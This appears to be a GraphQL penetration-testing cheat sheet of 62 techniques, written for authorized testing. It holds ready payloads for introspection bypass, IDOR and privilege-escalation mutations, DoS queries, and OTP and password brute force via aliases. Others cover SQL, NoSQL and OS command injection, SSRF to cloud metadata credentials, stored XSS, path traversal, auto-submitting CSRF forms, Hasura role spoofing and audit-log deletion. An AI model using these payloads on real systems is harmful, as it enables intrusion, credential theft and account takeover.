# GraphQL Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
query/PoC and when to use it. Grouped §A–§H. Foundation is PortSwigger; advanced entries
draw on OWASP's GraphQL cheat sheet, Escape/Assetnote/Doyensec research, HackTricks,
PayloadsAllTheThings, and real CVEs/bounty writeups. Keep brute force on your own test
accounts and DoS PoCs bounded. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

> **Count check:** §A 8 · §B 8 · §C 10 · §D 9 · §E 6 · §F 7 · §G 7 · §H 7 = **62**
> distinct techniques. Pick by what the schema exposes (`02`) and the engine (`01`).

---

## §A — Discovery & fingerprinting

**▸ A1. Universal `__typename` probe ★.** Confirm any path is GraphQL.
```json
{"query":"{__typename}"}        → {"data":{"__typename":"Query"}}
```

**▸ A2. Endpoint path sweep.** Fuzz `/graphql /v1/graphql /api /api/graphql /graphql/console
/graphiql /playground /query /gql …` with the `{__typename}` body; retry 404s with `/v1`.

**▸ A3. Transport/method switch detection ★.** Resend as GET (`?query={__typename}`) and
form-urlencoded POST. Either answering → CSRF + introspection-bypass surface (`§G`).

**▸ A4. IDE/console discovery.** Load `graphiql`/`playground`/`/console`/Apollo Sandbox;
an open IDE auto-introspects and gives a free schema + runner.

**▸ A5. Engine fingerprint (graphw00f) ★.** `graphw00f -d -f -t https://‹host›/graphql` —
benign+malformed queries → Apollo/graphene/graphql-ruby/Hasura/graphql-java/Yoga/… The
engine decides introspection defaults, suggestion leakage, batching, and CVEs.

**▸ A6. Error-wording fingerprint.** `"Did you mean"`→Apollo; `"Cannot query field"`→graphene;
`"doesn't exist on type"`→graphql-ruby; `"Validation error of type FieldUndefined"`→graphql-java.

**▸ A7. Root-type discovery.** `{"query":"{__schema{queryType{name} mutationType{name}
subscriptionType{name}}}"}` — tells you whether mutations/subscriptions even exist (BFLA scope).

**▸ A8. Server metadata tells.** Hasura → `/v1/graphql`, `/console`, `x-hasura-*` headers;
AppSync → `x-api-key`, `*.appsync-api.*.amazonaws.com`; HotChocolate → Banana Cake Pop.

---

## §B — Introspection & schema recovery

**▸ B1. Introspection probe.** `{"query":"{__schema{queryType{name}}}"}` — non-null = on.

**▸ B2. Full introspection query ★.** The complete `IntrospectionQuery` (types, fields,
args, inputs, enums, directives) — full text in `02` §B / `08`. Add `includeDeprecated:true`
to surface forgotten/unlocked fields.

**▸ B3. Legacy-directive strip.** If the full query errors, delete `onOperation`/
`onFragment`/`onField` flags from the `directives` selection (old servers reject them).

**▸ B4. Regex-whitespace introspection bypass ★.** Filter blocks literal `__schema{`;
GraphQL ignores whitespace/commas → `query{__schema\n{queryType{name}}}` or
`{__schema ,{...}}`.

**▸ B5. GET-method introspection bypass ★.** Introspection blocked for POST only →
`GET /graphql?query=query%7B__schema%7BqueryType%7Bname%7D%7D%7D`.

**▸ B6. Field-suggestion harvesting ★.** Near-miss field → `"Did you mean 'productInformation'?"`.
Walk types by guessing neighbours; survives disabled introspection unless suggestions are off.

**▸ B7. Clairvoyance blind recovery ★.** `clairvoyance -o schema.json -w wordlist.txt
https://‹host›/graphql` — brute field names, parse suggestions, rebuild Voyager/InQL schema.

**▸ B8. Targeted `__type` / recursive walk.** `{__type(name:"User"){fields{name type{name
ofType{name}}}}}` when `__schema` is filtered but `__type` isn't; recurse outward to rebuild.

---

## §C — Authorization & data access (full detail in `04`)

**▸ C1. `node(id:)` / `nodes(ids:)` IDOR ★.** Relay global-node fetch bypasses per-type
authz by reaching objects through the generic node resolver.
```graphql
{ node(id:"‹global-id›"){ ... on PrivateReport { title author } } }
```

**▸ C2. By-id direct object access ★.** A `product(id:)`/`user(id:)` query returns objects
the listing hides — supply an unlisted/other-user ID (classic BOLA, →`../idor`).
```graphql
{ product(id: 3) { id name listed price } }     # id 3 unlisted but still resolves
```

**▸ C3. Relay global-ID decode/forge ★.** Global IDs are usually `base64("Type:id")`.
Decode, change the id (and/or type), re-encode, replay through `node(id:)`.
```bash
echo -n "User:1001" | base64        # VXNlcjoxMDAx  → increment → re-encode → node(id:)
```

**▸ C4. Edges-vs-nodes authz gap.** Authz enforced on the connection edge but not on the
`node` it returns — select `edges{node{...}}` to read objects the direct query refuses.

**▸ C5. Nested-object authz pivot ★.** Server authorizes the root but not relationship
resolvers — walk from an owned object into others' data.
```graphql
{ me { orders { items { product { supplier { internalCostPrice } } } } } }
```

**▸ C6. Field-level authz gap.** Object is yours but a sensitive *field* isn't gated —
select it anyway (`passwordHash`, `isAdmin`, `ssn`, `apiToken`, `email`).
```graphql
{ user(id:"‹self›") { id passwordHash twoFactorSecret } }
```

**▸ C7. Implicit/deprecated/internal field access.** After schema recovery, select fields
the UI never requests (`adminNotes`, `internalOnly`, deprecated fields) — often unguarded.

**▸ C8. Mutation BFLA ★.** Invoke a privileged/undocumented mutation as a low-priv user
(→`../access-control`): role change, delete, create-admin, impersonate.
```graphql
mutation { updateUser(id:"‹self›", input:{role:"ADMIN"}) { id role } }
```

**▸ C9. Alias to dodge name-based authz.** When a guard blacklists a field *name*, request
it under an alias (and/or via `node`/fragment) so the check misses it.
```graphql
{ x: adminStats { revenue } }
```

**▸ C10. Argument/parameter smuggling for over-read.** Pass an extra/alternate argument the
resolver trusts (user id, org id, `includePrivate:true`) to widen what a field returns
(Detectify-style account-permission bypass).
```graphql
{ me(userId:"‹victim›") { email } }      # resolver trusts userId over session
```

---

## §D — DoS & resource exhaustion (full detail in `05`)

Keep these **bounded** on live targets — small N, measure latency, stop. Report the
*absence of limits*, not a sustained outage.

**▸ D1. Deeply nested query ★.** Exploit a cyclic relationship (`author↔posts`) to force
exponential resolution with no depth limit.
```graphql
{ post{author{posts{author{posts{author{posts{id}}}}}}} }   # extend depth as needed
```

**▸ D2. Circular/recursive relationship query.** Same idea via any A→B→A edge pair; one
modest query fans out to huge resolver counts.

**▸ D3. Circular fragment DoS.** Self/mutually-referential fragments. ⚑ Spec-compliant
engines *reject* cycles at validation — but some mis-handle them (parser blowup); and
nested *named* fragments drove **CVE-2025-32032** (Apollo Router query-planner thread
exhaustion).
```graphql
fragment A on Query { ...B }   fragment B on Query { ...A }   { ...A }
```

**▸ D4. Field duplication ★.** Repeat the same expensive field hundreds of times in one
selection set — each resolves independently.
```graphql
{ me{email email email email email email ... } }
```

**▸ D5. Alias-based field overloading ★.** Aliases let you repeat a field with *distinct*
names (duplicates of the same field are otherwise merged) — 1000 aliases = 1000 resolver
runs, 1 request.
```graphql
{ a1:expensiveSearch(q:"x"){id} a2:expensiveSearch(q:"x"){id} ... a1000:... }
```

**▸ D6. Directive overloading.** Pile on repeated directives to stress validation/parsing.
```graphql
{ me { email @include(if:true) @include(if:true) @include(if:true) ... } }
```

**▸ D7. Unbounded list argument ★.** Request a huge page size / first:N with no cap.
```graphql
{ posts(first: 99999999) { comments(first: 99999999) { author { name } } } }
```

**▸ D8. Array-batch amplification.** One HTTP body = array of heavy operations; multiplies
D1/D4/D7 and often slips rate limits (`§E`).
```json
[{"query":"{posts(first:100000){id}}"}, {"query":"{posts(first:100000){id}}"}, ...]
```

**▸ D9. Introspection-as-DoS.** The recursive `IntrospectionQuery` on a large schema is
itself expensive; deeply nested `ofType` chains amplify it. Pairs with D3 on vulnerable
planners.

---

## §E — Batching & alias abuse for rate-limit / auth bypass (full detail in `05`)

**▸ E1. Array batching ★.** POST a JSON array of operations; many servers execute all,
counting one HTTP request → defeats per-request rate limits, WAFs, SIEM.
```json
[{"query":"mutation{login(user:\"a\",password:\"p1\"){token}}"},
 {"query":"mutation{login(user:\"a\",password:\"p2\"){token}}"}]
```

**▸ E2. Alias-based batching ★.** Pack many calls into *one* operation via aliases — works
even where array batching is disabled.
```graphql
mutation { t1:login(user:"a",password:"p1"){token} t2:login(user:"a",password:"p2"){token} }
```

**▸ E3. OTP/2FA brute via aliases ★.** Sweep a short code space in one request; per-HTTP
limiters never increment.
```graphql
mutation { c0000:verify2FA(otp:"0000"){token} c0001:verify2FA(otp:"0001"){token} ... c9999:verify2FA(otp:"9999"){token} }
```

**▸ E4. Password/login brute via aliases ★.** PortSwigger's rate-limit-bypass lab pattern.
```graphql
query { a:login(u:"carlos",p:"123456"){success} b:login(u:"carlos",p:"password"){success} ... }
```

**▸ E5. Alias field enumeration (oracle).** Check existence/validity of many
users/emails/codes in one request (user-enum, discount/coupon validity).
```graphql
query { d1:checkDiscount(code:"A1"){valid} d2:checkDiscount(code:"A2"){valid} ... }
```

**▸ E6. Variable-set batching.** One parameterized operation + array batch of
`{query,variables}` — same payload, many values; dodges body-pattern WAFs.
```json
[{"query":"query($c:Int){isValidDiscount(code:$c){valid}}","variables":{"c":1}}, ...]
```

---

## §F — Injection via resolver arguments & variables (full detail in `06`)

Every scalar argument is a sink into whatever the resolver does. Carry the payload in
**variables** for typed delivery + WAF evasion.

**▸ F1. SQLi via argument ★.** Arg flows into an unparameterized query (→`../sqli`).
```graphql
{ users(filter:"name='x' OR 1=1-- -"){ id email } }
{ product(id:"1 UNION SELECT username,password FROM users-- -"){ name } }
```

**▸ F2. NoSQLi via argument ★.** JSON/object arguments map to Mongo operators (→`../nosqli`).
```json
{"query":"query($f:JSON){users(filter:$f){email}}","variables":{"f":{"password":{"$ne":null}}}}
{"query":"...","variables":{"f":{"$where":"sleep(3000)"}}}
```

**▸ F3. OS command injection via resolver.** Arg reaches a shell/`exec` (→`../command-injection`).
```graphql
{ ping(host:"127.0.0.1; id") { output } }
{ convert(filename:"a.png|whoami") { url } }
```

**▸ F4. SSRF via resolver ★.** A `url`/`host`/`webhook`/`image`/`callback` argument drives
a server-side fetch (→`../ssrf`); point at `169.254.169.254` etc.
```graphql
{ fetchUrl(url:"http://169.254.169.254/latest/meta-data/iam/security-credentials/") { body } }
mutation { createWebhook(url:"http://‹ID›.oast.site/") { id } }
```

**▸ F5. Stored/second-order injection via mutation input.** A mutation stores your payload
(name/bio/filename); it fires when rendered elsewhere (stored XSS →`../xss`) or read into a
later query (second-order SQLi).
```graphql
mutation { updateProfile(input:{bio:"<img src=x onerror=print()>"}){ id } }
```

**▸ F6. Path traversal / LFI via argument.** A `file`/`path`/`template` arg (→`../lfi-path-traversal`).
```graphql
{ report(path:"../../../../etc/passwd") { content } }
```

**▸ F7. Variable type-coercion / operation injection.** Abuse loose typing — send an array
where a scalar is expected, inject via custom `JSON`/`Upload` scalars, or smuggle extra
input fields (mass assignment / BOPLA) the UI never sets.
```json
{"query":"mutation($i:CreateUserInput!){createUser(input:$i){id}}","variables":{"i":{"name":"x","role":"ADMIN","isVerified":true}}}
```

---

## §G — Transport, CSRF & persisted-query abuse (full detail in `06`)

**▸ G1. GraphQL CSRF via GET ★.** Server accepts GET for state-changing ops and doesn't
check content-type/CSRF token → a cross-site link/`<img>` fires it.
```html
<img src="https://‹host›/graphql?query=mutation%7BchangeEmail(email%3A%22attacker%40evil.test%22)%7Bok%7D%7D">
```

**▸ G2. GraphQL CSRF via form-urlencoded POST ★.** Browser can send this cross-site; if
the endpoint parses `query=` from a form body it executes.
```html
<form action="https://‹host›/graphql" method="POST">
  <input name="query" value="mutation{changeEmail(email:&quot;attacker@evil.test&quot;){ok}}">
</form><script>document.forms[0].submit()</script>
```

**▸ G3. operationName / multi-operation selection.** Ship several named operations; pick
one with `operationName`. Smuggles a benign-looking doc past review while running the real op.
```json
{"query":"query Safe{me{id}} mutation Evil{deleteUser(id:\"2\")}","operationName":"Evil"}
```

**▸ G4. Persisted-query (APQ) abuse / WAF bypass ★.** Apollo APQ keys a query by
`extensions.persistedQuery.sha256Hash`. Register your own query under its hash, or send
hash+query so inspection keyed only on the stored hash misses the body; `PersistedQueryNotFound`
tells you APQ is live.
```json
{"query":"{__typename}","extensions":{"persistedQuery":{"version":1,"sha256Hash":"‹sha256(query)›"}}}
```

**▸ G5. Batching to bypass WAF/IDS ★.** An array batch or a single aliased op is one HTTP
request, so request-level WAF/rate/anomaly rules never fire on the inner operations (`§E`).

**▸ G6. Content-type confusion.** Send JSON payloads under `text/plain` /
`application/x-www-form-urlencoded`, or JSON-with-charset, to dodge content-type-based CSRF
defenses and JSON-only WAF rules.

**▸ G7. Subscription/WebSocket auth abuse.** `graphql-ws` servers that authenticate only at
`connection_init` (not per-operation) let you subscribe to events across tenants; also a DoS
and data-leak surface.
```json
{"type":"connection_init","payload":{"Authorization":"Bearer ‹low-priv›"}}
```

---

## §H — Auto-generated API & filter-operator abuse

Hasura/PostGraphile/HotChocolate auto-expose rich `where`/filter operators; these become
oracles and auto-CRUD even when row authz "works."

**▸ H1. Hasura `_like`/`_ilike`/`_regex` boolean oracle ★.** Attach pattern predicates to a
protected column (e.g. via a computed field returning `SETOF`) and extract it char-by-char
from row presence/absence — **CVE-2026-54698**.
```graphql
{ users(where:{password:{_like:"a%"}}){ id } }      # row returned ⇒ starts with 'a'
{ users(where:{ssn:{_regex:"^123"}}){ id } }
```

**▸ H2. Comparison/`_in`/`_nin` enumeration.** `_gt`/`_lt`/`_in` narrow a value by
binary-search on row visibility — faster than `_like` for numeric/enum columns.
```graphql
{ accounts(where:{balance:{_gt:1000000}}){ id } }
```

**▸ H3. Aggregate/count exfiltration.** Auto-generated `*_aggregate{aggregate{count sum
avg max}}` leaks totals/extremes of columns you can't list directly.
```graphql
{ users_aggregate(where:{is_admin:{_eq:true}}){ aggregate{ count } } }
```

**▸ H4. Auto-generated CRUD mutation BFLA ★.** Hasura/PostGraphile expose
`insert_*`/`update_*`/`delete_*` per table; a role that shouldn't write often can.
```graphql
mutation { update_users(where:{id:{_eq:"‹self›"}}, _set:{role:"admin"}){ affected_rows } }
mutation { delete_audit_log(where:{}){ affected_rows } }
```

**▸ H5. `x-hasura-*` role/header spoofing ★.** Send `x-hasura-role: admin` /
`x-hasura-user-id` (or hit the unauthenticated default role) when the admin secret or JWT
claims aren't enforced (→`../access-control`).
```http
x-hasura-role: admin
x-hasura-admin-secret: ‹guess/leak›
```

**▸ H6. `order_by`/`distinct_on` as an oracle.** Where filtering is locked but sorting on a
hidden column isn't, infer values from result ordering (identifier-injection analogue).
```graphql
{ users(order_by:{password:asc}, limit:1){ id } }
```

**▸ H7. Relationship traversal to protected tables.** Auto-generated object/array
relationships let you reach a table you can't query directly by nesting through one you can.
```graphql
{ my_orders{ customer{ internal_credit_score payment_methods{ pan } } } }
```

---

## Choosing fast

- No schema yet? → §A (find/fingerprint) then §B (introspect/recover).
- Can read the schema? → §C for by-id/mutation authz, scan args for §F sinks.
- Rate limit / OTP / 2FA / login in the way? → §E.
- Need to show DoS exposure? → §D (bounded).
- Browser-deliverable / WAF in the way? → §G.
- Hasura/PostGraphile/HotChocolate? → §H.
